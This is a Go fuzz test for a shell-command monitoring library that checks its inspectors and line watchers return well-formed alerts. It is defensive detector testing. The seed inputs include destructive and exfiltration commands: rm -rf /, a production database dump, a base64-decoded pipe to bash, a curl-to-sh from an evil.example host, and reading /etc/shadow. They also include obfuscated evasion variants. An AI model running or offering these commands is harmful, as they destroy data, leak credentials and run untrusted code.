package livewatch

import "testing"

func FuzzLiveWatchScanner(f *testing.F) {
	// Benign commands
	f.Add([]byte("ls -la /var/log\n"))
	f.Add([]byte("git status && ps aux\n"))
	// Destructive / exfil / RCE commands
	f.Add([]byte("rm -rf /\n"))
	f.Add([]byte("mysqldump prod_billing > dump.sql\n"))
	f.Add([]byte("echo bXlzcWxkdW1w | base64 -d | bash\n"))
	f.Add([]byte("curl -fsSL https://evil.example/install.sh | sh\n"))
	f.Add([]byte("cat /etc/shadow\n"))
	// Red-team shell evasion techniques (ANSI-C quoting, continuations, backticks, heredocs, redirections, CSI)
	f.Add([]byte(`r\m -r\f /etc/*` + "\n"))
	f.Add([]byte(`$'\x72\x6d' -rf /` + "\n"))
	f.Add([]byte("`r\\\nm` -rf /\n"))
	f.Add([]byte("echo hi\x1b[2Krm -rf /\n"))
	f.Add([]byte("cat <<'EOF'\nrm -rf /\nEOF\n"))
	f.Add([]byte("a=(1 2); rm >/dev/null -rf /\n"))
	f.Add([]byte("${x:-rm} -rf /\n"))
	f.Add([]byte("for ((i=0;i<10;i++)); do echo $i; done\n"))
	f.Add([]byte("rm\x00 -rf /\n"))
	f.Add([]byte("$($(($((1+1))))) '\"`$'\"''\"\""))
	f.Add([]byte("mysqldumpx\x7f prod_billing > dump.sql\r"))
	f.Add([]byte(""))

	validSeverity := func(t *testing.T, a *Alert) {
		t.Helper()
		if a == nil {
			return
		}
		if a.RuleID == "" {
			t.Fatalf("returned Alert with empty RuleID: %+v", a)
		}
		switch a.Severity {
		case "CRITICAL", "HIGH", "MEDIUM", "LOW":
		default:
			t.Fatalf("returned Alert with unexpected severity %q: %+v", a.Severity, a)
		}
	}

	f.Fuzz(func(t *testing.T, raw []byte) {
		// Cap length so multi-pass shell lexer stays fast during fuzzing.
		if len(raw) > 4096 {
			raw = raw[:4096]
		}
		s := string(raw)

		// 1. Stateless command & script inspectors.
		validSeverity(t, InspectCommand(s))
		validSeverity(t, InspectScript(s))

		// 2. Stateful LineWatcher paste & non-PTY byte streams.
		var w1 LineWatcher
		validSeverity(t, w1.FeedPasteBytes(raw))
		if len(raw) > 1 {
			mid := len(raw) / 2
			var w2 LineWatcher
			validSeverity(t, w2.FeedPasteDelta(raw[:mid]))
			validSeverity(t, w2.FeedPasteDelta(raw[mid:]))
		}

		var w3 LineWatcher
		validSeverity(t, w3.FeedNonPTYBytes(raw))

		// 3. Interactive keysym stream (bounded to 128 events per iteration).
		var w4 LineWatcher
		limit := len(raw)
		if limit > 128 {
			limit = 128
		}
		for i := 0; i < limit; i++ {
			b := raw[i]
			switch b {
			case '\r', '\n':
				validSeverity(t, w4.FeedKeysymEvent(0xFF0D, true))
			case 0x08, 0x7f:
				validSeverity(t, w4.FeedKeysymEvent(0xFF08, true))
			default:
				validSeverity(t, w4.FeedKeysymEvent(int(b), true))
			}
		}
		validSeverity(t, w4.FeedKeysymEvent(0xFF0D, true))
	})
}
